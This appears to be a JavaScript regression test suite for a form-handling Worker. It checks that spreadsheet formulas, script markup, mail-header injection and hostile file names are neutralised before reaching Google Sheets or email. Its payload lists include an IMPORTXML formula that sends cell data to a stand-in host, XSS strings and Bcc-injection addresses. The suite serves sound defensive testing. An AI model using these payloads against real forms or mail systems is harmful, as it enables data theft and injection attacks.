// Checklist E7: regression tests for E2 (no formulas reach Google Sheets) and
// E3 (form values are escaped in every email), driven through the real
// /submit route. All data is fake and every network call is stubbed.
import { test, beforeEach, afterEach } from 'node:test';
import assert from 'node:assert/strict';
import worker from '../src/index.js';
import { MAX_LENGTH } from '../src/lib/validate.js';
import { downloadName } from '../src/lib/files.js';
import { formatEventDate } from '../src/lib/events.js';
import { emailLayout } from '../src/templates/layout.js';
import { makeEnv, stubFetch, forms, submitRequest, tokenRequest, fakeEvent, file, bytes } from './helpers.js';

const realFetch = globalThis.fetch;
let calls;
let event;
beforeEach(() => { calls = stubFetch(); event = fakeEvent(); });
afterEach(() => { globalThis.fetch = realFetch; });

async function send(data) {
  const env = await makeEnv();
  calls = stubFetch();
  const res = await worker.fetch(submitRequest(data), env);
  return { status: res.status, body: await res.json(), env };
}

// ---- Payloads ---------------------------------------------------------------

const PAYLOADS = [
  '=1+1',
  '=IMPORTXML(CONCAT("http://x.example/?",A1),"//a")',
  '=HYPERLINK("http://x.example","click")',
  '+49 151 0000000',
  '-2',
  '@SUM(A1)',
  "'quoted",
  "''double quoted",
  '0151 0000000',
  '   =1+1',
  '\t=1',
  '\n=1',
  '\r=1',
  '\r\n=1',
  '\t\r\n =1',
  ' =1', // no-break space
  '　=1', // ideographic space
  '﻿=1', // byte order mark
  '​=1', // zero-width space
  '‮=1', // right-to-left override
  '\u0000=1',
  '\u0001+1',
  '\u001b-1',
  '\u007f@A1',
  '＝1+1', // full-width =
  '＋1', // full-width +
  '－1', // full-width -
  '＠SUM(A1)', // full-width @
  '<script>alert(1)</script>',
  '<img src=x onerror=alert(1)>',
  '"><a href="javascript:alert(1)">x</a>',
  "'><svg onload=alert(1)>",
  '<a href=javascript:alert(1)>',
  '&amp; &lt;b&gt; &#60;script&#62;',
  'Grüße 😀 ❤️ 日本語',
  'abc‮txt.exe',
  'a\u0000b\u0007c\u001bd\u007fe',
  'line one\nline two\r\n<b>three</b>',
  'Erika "Ricky" O\'Brien & Co.'
];

// Strings exactly at a field's limit (they must pass) and one character over
// it (they must be refused).
function longPayloads(field) {
  const max = MAX_LENGTH[field] || 200;
  return {
    atLimit: ['=' + 'A'.repeat(max - 1), '<'.repeat(max), '+' + '&'.repeat(max - 1), '😀'.repeat(Math.floor(max / 2))],
    overLimit: ['=' + 'A'.repeat(max), '<'.repeat(max + 1)]
  };
}

// Valid email addresses that would still be dangerous as a Sheet cell or in HTML.
const EMAIL_PAYLOADS = [
  '=1+1@example.org',
  '=IMPORTXML(A1,B1)@example.org',
  '+49@example.org',
  '-2@example.org',
  "'quoted@example.org",
  '＝1@example.org',
  '<b>x</b>@example.org',
  '"><svg/onload=alert(1)>@example.org',
  'a&amp;b@example.org',
  '  erika@example.org  '
];

// CR/LF (and other control characters) in an address could add mail headers
// in any system that builds them from the reply-to or recipient.
const HEADER_INJECTION = [
  'erika@example.org\r\nBcc: victim@example.net',
  'erika@example.org\nBcc:victim@example.net',
  '\r\nBcc:victim@example.net',
  '\nBcc:victim@example.net',
  '\rBcc:victim@example.net',
  'erika@example.org\r\n',
  'erika@example.org\n',
  '\terika@example.org',
  'erika@example.org\u0000',
  'erika@example.org\u0000Bcc:victim@example.net',
  'erika@example.org\r\nSubject: hacked'
];

// ---- Expectations -----------------------------------------------------------

// Multipart form data turns every line break into CRLF, so that is what the
// Worker receives. The parser also drops a byte order mark at the start.
const received = v => v.replace(/\r\n|\r|\n/g, '\r\n').replace(/^﻿/, '');

// What the notification templates must show for a value.
const esc = v => String(v).replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));

// Characters a spreadsheet may skip before deciding whether a value is a
// formula: whitespace (tab, CR, LF, no-break space…), other control characters
// and invisible format characters (zero-width space, bidi overrides, BOM).
const IGNORABLE = /^[\s\p{Cc}\p{Cf}]*/u;
// ASCII formula triggers and their full-width forms.
const TRIGGER = /^[=+\-@＝＋－＠]/;

function assertCellIsPlain(cell, ctx) {
  assert.equal(typeof cell, 'string', `${ctx}: cell is not a string`);
  if (cell.startsWith("'")) return; // Sheets stores the rest as text
  assert.ok(!TRIGGER.test(cell.replace(IGNORABLE, '')), `${ctx}: cell would run as a formula: ${JSON.stringify(cell)}`);
}

function assertRowIsPlain(row, ctx) {
  assert.ok(Array.isArray(row) && row.length > 0, `${ctx}: no row`);
  row.forEach((cell, i) => assertCellIsPlain(cell, `${ctx} [col ${i}]`));
}

// The submitted value must reach the Sheet unchanged, apart from the quote.
// Addresses may be stored with or without surrounding spaces.
// A leading byte-order mark may or may not survive form parsing, depending on
// the runtime (Node 22 drops it, Node 24 keeps it), so it is ignored here.
function assertRowHolds(row, value, ctx, { trim = false } = {}) {
  const norm = s => {
    const noBom = s.replace(/^('?)\uFEFF/, '$1');
    return trim ? noBom.trim() : noBom;
  };
  const v = norm(received(value));
  const found = row.some(cell => norm(cell) === v || norm(cell) === norm(`'${v}`) || (cell.startsWith("'") && norm(cell.slice(1)) === v));
  assert.ok(found, `${ctx}: ${JSON.stringify(v)} not found in row ${JSON.stringify(row)}`);
}

const TAG_ALLOWED = /^<\/?(div|h1|h2|p|table|tr|td|br|a)(\s[^<>]*)?>$/;
const LINK_ALLOWED = /^<a href="https:\/\/(worker\.example\/files\/join%2F[^"<>\s]+|docs\.google\.com\/spreadsheets\/d\/[^"<>\s]+|munich-business-society\.com\/newsletter\/\?lang=(en|de)#t=[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+)"( style="[^"<>]*")?>$/;

const SUBJECTS = new Set([
  'New membership application', 'New contact form message',
  'Please confirm your newsletter signup', 'Bitte bestätige deine Newsletter-Anmeldung',
  `New event registration: ${'Testevent'}`,
  "We've received your application", 'Message received',
  "We've received your registration: Test Event"
]);

// Every email the Worker builds sits in the fixed ICC layout
// (src/templates/layout.js): its frame is compared byte for byte, and only what
// is inside it, where form values can end up, goes through the checks below.
const LAYOUT_FRAMES = ['en', 'de'].map(lang => emailLayout('\u0000', lang).split('\u0000'));

function stripLayout(html, ctx) {
  const frame = LAYOUT_FRAMES.find(([pre, post]) => html.startsWith(pre) && html.endsWith(post));
  assert.ok(frame, `${ctx}: html is not wrapped in the ICC layout: ${html}`);
  return html.slice(frame[0].length, html.length - frame[1].length);
}

function assertHtmlIsSafe(fullHtml, ctx) {
  assert.equal(typeof fullHtml, 'string', `${ctx}: no html`);
  const html = stripLayout(fullHtml, ctx);
  assert.ok(!/<\s*\/?\s*(script|img|svg|iframe|object|embed|style|form|input|base|meta|link)\b/i.test(html), `${ctx}: dangerous tag in ${html}`);
  const tags = html.match(/<[^>]*>/g) || [];
  for (const tag of tags) {
    assert.match(tag, TAG_ALLOWED, `${ctx}: unexpected tag ${tag}`);
    assert.ok(!/\son[a-z]+\s*=/i.test(tag), `${ctx}: event handler in ${tag}`);
    assert.ok(!/javascript:|data:|vbscript:/i.test(tag), `${ctx}: script URL in ${tag}`);
    if (/^<a\s/i.test(tag)) assert.match(tag, LINK_ALLOWED, `${ctx}: unexpected link ${tag}`);
  }
  // Outside the template's own tags there is no raw < or >, so user input
  // can neither open a tag nor close an attribute.
  assert.ok(!/[<>]/.test(html.replace(/<[^>]*>/g, '')), `${ctx}: raw angle bracket outside a tag`);
}

function assertEmailsAreSafe(emails, ctx) {
  for (const [i, email] of emails.entries()) {
    const c = `${ctx} email ${i}`;
    assert.ok(SUBJECTS.has(email.subject), `${c}: unexpected subject ${JSON.stringify(email.subject)}`);
    for (const key of ['to', 'reply_to']) {
      if (email[key] === undefined) continue;
      for (const addr of [].concat(email[key])) {
        assert.equal(typeof addr, 'string', `${c}: ${key}`);
        assert.ok(!/[\s\p{Cc}\p{Cf}]/u.test(addr), `${c}: ${key} holds whitespace or control characters: ${JSON.stringify(addr)}`);
      }
    }
    if (email.template) {
      // The event auto-reply carries only values from the event list.
      assert.equal(email.html, undefined, c);
      assert.deepEqual(email.template.variables, {
        EVENT_TITLE: event.en.title, EVENT_DATE: formatEventDate(event.iso, 'en'),
        EVENT_TIME: event.time, EVENT_LOCATION: event.location
      }, c);
    } else {
      assertHtmlIsSafe(email.html, c);
    }
  }
}

// Fields whose value is shown in the board's notification email, and how.
const SHOWN = {
  join: { firstname: 'line', lastname: 'line', email: 'line', motivation: 'multi', interests: 'multi' },
  event: { firstname: 'line', lastname: 'line' },
  contact: { firstname: 'line', lastname: 'line', email: 'line', message: 'multi' }
};

function assertShownEscaped(html, type, field, value, ctx) {
  const how = SHOWN[type][field];
  if (!how) return;
  let expected = esc(received(value));
  if (how === 'multi') expected = expected.replace(/\n/g, '<br>');
  assert.ok(html.includes(expected), `${ctx}: escaped value ${JSON.stringify(expected)} missing from ${html}`);
  if (/[<>&"']/.test(value)) assert.ok(!html.includes(received(value)), `${ctx}: unescaped value in ${html}`);
}

// A submission that must go through: one Sheet row, a notification and an
// auto-reply, all safe.
async function assertAcceptedAndSafe(type, field, value) {
  const ctx = `${type}.${field}=${JSON.stringify(value).slice(0, 60)}`;
  const { status, body } = await send(forms[type]({ [field]: value }));
  assert.equal(status, 200, `${ctx}: ${JSON.stringify(body)}`);
  const rows = calls.sheetRows();
  assert.equal(rows.length, 1, ctx);
  assertRowIsPlain(rows[0], ctx);
  if (field !== 'news_consent') assertRowHolds(rows[0], value, ctx, { trim: field.endsWith('email') });
  const emails = calls.emails();
  assert.equal(emails.length, 2, ctx);
  assertEmailsAreSafe(emails, ctx);
  const notification = emails.find(e => e.to === 'board@example.org');
  assertShownEscaped(notification.html, type, field, field.endsWith('email') ? value.trim() : value, ctx);
}

// Newsletter (double opt-in): the signup writes no row and sends one email,
// to the address, holding no form text. The row is written on confirm, and
// must be plain text too.
async function assertNewsletterAcceptedAndSafe(field, value) {
  const ctx = `newsletter.${field}=${JSON.stringify(value).slice(0, 60)}`;
  const { status, body, env } = await send(forms.newsletter({ [field]: value }));
  assert.equal(status, 200, `${ctx}: ${JSON.stringify(body)}`);
  assert.equal(calls.sheetRows().length, 0, ctx);
  const emails = calls.emails();
  assert.equal(emails.length, 1, ctx);
  assertEmailsAreSafe(emails, ctx);
  const address = field === 'news_email' ? value.trim() : 'erika@example.org';
  assert.equal(emails[0].to, address, ctx);
  const link = emails[0].html.match(/href="([^"]*\/newsletter\/[^"]*)"/)[1];
  const text = stripLayout(emails[0].html, ctx).replace(link, '');
  for (const shown of [address, received(String(value)).trim()]) assert.ok(!text.includes(shown), `${ctx}: form text in the email`);
  const res = await worker.fetch(tokenRequest('confirm', new URL(link).hash.slice('#t='.length)), env);
  assert.equal(res.status, 200, ctx);
  const rows = calls.sheetRows();
  assert.equal(rows.length, 1, ctx);
  assertRowIsPlain(rows[0], ctx);
  if (field === 'news_email') assertRowHolds(rows[0], value, ctx, { trim: true });
  return rows[0];
}

// Addresses the newsletter refuses outright (it sends the address a link).
const NEWSLETTER_REFUSED = /[,;<>"]/;

// A submission that must be refused before anything leaves the Worker.
async function assertRefusedAndNothingSent(type, field, value, label = JSON.stringify(String(value)).slice(0, 60)) {
  const ctx = `${type}.${field}=${label}`;
  const { status, body, env } = await send(forms[type]({ [field]: value }));
  assert.equal(status, 400, `${ctx}: ${JSON.stringify(body)}`);
  assert.equal(calls.length, 0, `${ctx}: ${calls.map(c => c.host).join(', ')}`);
  assert.equal(env.UPLOADS.objects.size, 0, ctx);
  return body;
}

// ---- Free-text fields: every payload is accepted, stored as text, escaped ---

const FREE_TEXT = {
  join: ['firstname', 'lastname', 'motivation', 'interests'],
  event: ['firstname', 'lastname'],
  contact: ['firstname', 'lastname', 'message']
};

for (const [type, fields] of Object.entries(FREE_TEXT)) {
  for (const field of fields) {
    test(`${type}.${field}: formula, markup and control-character payloads reach Sheet and email only as text`, async () => {
      for (const value of PAYLOADS) await assertAcceptedAndSafe(type, field, value);
      const { atLimit, overLimit } = longPayloads(field);
      for (const value of atLimit) await assertAcceptedAndSafe(type, field, value);
      for (const value of overLimit) await assertRefusedAndNothingSent(type, field, value, `${value.length} chars`);
    });
  }
}

// ---- Email fields -------------------------------------------------------------

const EMAIL_FIELDS = [['join', 'email'], ['event', 'email'], ['contact', 'email'], ['newsletter', 'news_email']];

for (const [type, field] of EMAIL_FIELDS) {
  test(`${type}.${field}: valid but formula-like or markup addresses stay text`, async () => {
    for (const value of EMAIL_PAYLOADS) {
      // Every form refuses brackets and quotes in an address (NEWSLETTER_REFUSED).
      if (NEWSLETTER_REFUSED.test(value)) await assertRefusedAndNothingSent(type, field, value);
      else if (type !== 'newsletter') await assertAcceptedAndSafe(type, field, value);
      else await assertNewsletterAcceptedAndSafe(field, value);
    }
    // The reply-to and the auto-reply go to the address without the spaces.
    await send(forms[type]({ [field]: '  erika@example.org  ' }));
    const emails = calls.emails();
    for (const e of emails) {
      if (e.reply_to !== undefined && e.to === 'board@example.org') assert.equal(e.reply_to, 'erika@example.org', type);
      if (e.to !== 'board@example.org') assert.equal(e.to, 'erika@example.org', type);
    }
  });

  test(`${type}.${field}: CR, LF and other control characters are refused (no header injection)`, async () => {
    for (const value of HEADER_INJECTION) await assertRefusedAndNothingSent(type, field, value);
    // Payloads that aren't addresses at all.
    for (const value of PAYLOADS) {
      if (/^\S+@\S+\.\S{2,}$/.test(value.trim())) continue;
      await assertRefusedAndNothingSent(type, field, value);
    }
  });
}

// ---- Fields with a fixed format: payloads are refused -------------------------

const FIXED = {
  join: ['university', 'level', 'studyprogram', 'language'],
  event: ['university', 'level', 'studyprogram', 'semester', 'membership', 'event_id'],
  contact: ['role']
};

for (const [type, fields] of Object.entries(FIXED)) {
  test(`${type}: dropdown and id fields refuse every payload`, async () => {
    for (const field of fields) {
      for (const value of PAYLOADS) {
        const { status } = await send(forms[type]({ [field]: value }));
        // An unknown event id is a 409, everything else a validation error.
        assert.ok(status === 400 || (field === 'event_id' && status === 409), `${type}.${field}=${JSON.stringify(value)}: ${status}`);
        assert.equal(calls.length, 0, `${type}.${field}=${JSON.stringify(value)}`);
      }
    }
  });
}

test('event.phone: phone numbers that look like formulas are stored as text, everything else is refused', async () => {
  for (const value of ['+49 151 0000000', '+1 (555) 000-0000', '0151 0000000', '(089) 000000']) {
    await assertAcceptedAndSafe('event', 'phone', value);
  }
  for (const value of PAYLOADS) {
    const v = value.trim();
    if (/^[+(\d][\d\s()\/.-]{5,24}$/.test(v)) continue; // a real phone number
    await assertRefusedAndNothingSent('event', 'phone', value);
  }
  await assertRefusedAndNothingSent('event', 'phone', '+49 151 0000000\r\n=1+1');
});

test('newsletter.news_consent: payloads are never shown or stored', async () => {
  for (const value of PAYLOADS) {
    if (!value.trim()) continue;
    const row = await assertNewsletterAcceptedAndSafe('news_consent', value);
    assert.equal(row.length, 7, value);
    assert.equal(row[0], 'erika@example.org', value);
    // Columns B and C are the Worker's own timestamps (e.g. 2026-12-20 ...),
    // which can contain a short payload such as "-2" by chance.
    assert.ok(!row.some((cell, i) => i !== 1 && i !== 2 && cell.includes(received(value).trim())), value);
    assert.match(row[1], /^\d{4}-\d{2}-\d{2} \d{2}:\d{2}(:\d{2})?$/, value);
    assert.match(row[2], /^\d{4}-\d{2}-\d{2} \d{2}:\d{2}(:\d{2})?$/, value);
  }
});

// ---- Upload file names ------------------------------------------------------

const HOSTILE_NAMES = [
  '"><img src=x onerror=alert(1)>.pdf',
  '<script>alert(1)</script>.pdf',
  "'><svg onload=alert(1)>.pdf",
  'javascript:alert(1).pdf',
  '=1+1.pdf',
  'a&amp;b &lt;i&gt;.pdf',
  'cv‮fdp.exe',
  'cv\r\n<b>x</b>.pdf',
  'cv\u0000\u0007.pdf',
  '..\\..\\<i>x</i>.pdf',
  '😀 Lebenslauf Müller.pdf',
  '<'.repeat(300) + '.pdf'
];

test('join: hostile upload file names are escaped in the notification', async () => {
  for (const name of HOSTILE_NAMES) {
    for (const field of ['cv', 'enrollment']) {
      const ctx = `${field} named ${JSON.stringify(name).slice(0, 60)}`;
      const upload = file(bytes.pdf(), name, 'application/pdf');
      const { status, body, env } = await send(forms.join({ [field]: upload }));
      assert.equal(status, 200, `${ctx}: ${JSON.stringify(body)}`);
      assertRowIsPlain(calls.sheetRows()[0], ctx);
      const emails = calls.emails();
      assertEmailsAreSafe(emails, ctx);
      const html = emails.find(e => e.to === 'board@example.org').html;
      const shown = downloadName(name, 'application/pdf');
      assert.ok(html.includes(`>${esc(shown)}</a>`), `${ctx}: ${html}`);
      assert.equal(env.UPLOADS.objects.size, 2, ctx);
    }
  }
});

// ---- Wrong types ------------------------------------------------------------

const TEXT_FIELDS = {
  join: ['firstname', 'lastname', 'email', 'university', 'level', 'studyprogram', 'language', 'motivation', 'interests'],
  event: ['event_id', 'membership', 'firstname', 'lastname', 'email', 'phone', 'university', 'level', 'studyprogram', 'semester'],
  contact: ['firstname', 'lastname', 'email', 'role', 'message'],
  newsletter: ['news_email', 'news_consent']
};

const fileAsText = () => file(new TextEncoder().encode('=1+1 <script>alert(1)</script>'), '=1+1<img src=x onerror=alert(1)>.txt', 'text/plain');

for (const [type, fields] of Object.entries(TEXT_FIELDS)) {
  test(`${type}: a file in place of any text field is refused and nothing is sent`, async () => {
    for (const field of fields) {
      const body = await assertRefusedAndNothingSent(type, field, fileAsText(), 'File');
      assert.ok(body.errors && body.errors[field], `${type}.${field}: ${JSON.stringify(body)}`);
    }
  });
}

test('a file as the form type is refused and nothing is sent', async () => {
  const data = forms.contact();
  data.set('formType', fileAsText());
  const env = await makeEnv();
  calls = stubFetch();
  const res = await worker.fetch(submitRequest(data), env);
  assert.equal(res.status, 400);
  assert.equal(calls.length, 0);
});

test('join: text in place of an upload is refused and nothing is stored or sent', async () => {
  for (const field of ['cv', 'enrollment']) {
    for (const value of ['<img src=x onerror=alert(1)>', '=1+1', 'cv.pdf']) {
      await assertRefusedAndNothingSent('join', field, value);
    }
  }
});

test('newsletter.news_name: payloads are stored only as plain text, control characters refused', async () => {
  for (const value of PAYLOADS) {
    if (!value.trim()) continue;
    if (/[\u0000-\u001f\u007f]/.test(value) || value.length > 100) {
      await assertRefusedAndNothingSent('newsletter', 'news_name', value);
      continue;
    }
    const row = await assertNewsletterAcceptedAndSafe('news_name', value);
    assert.equal(row.length, 7, value);
    assertRowHolds(row, value, `newsletter.news_name=${value}`, { trim: true });
  }
});
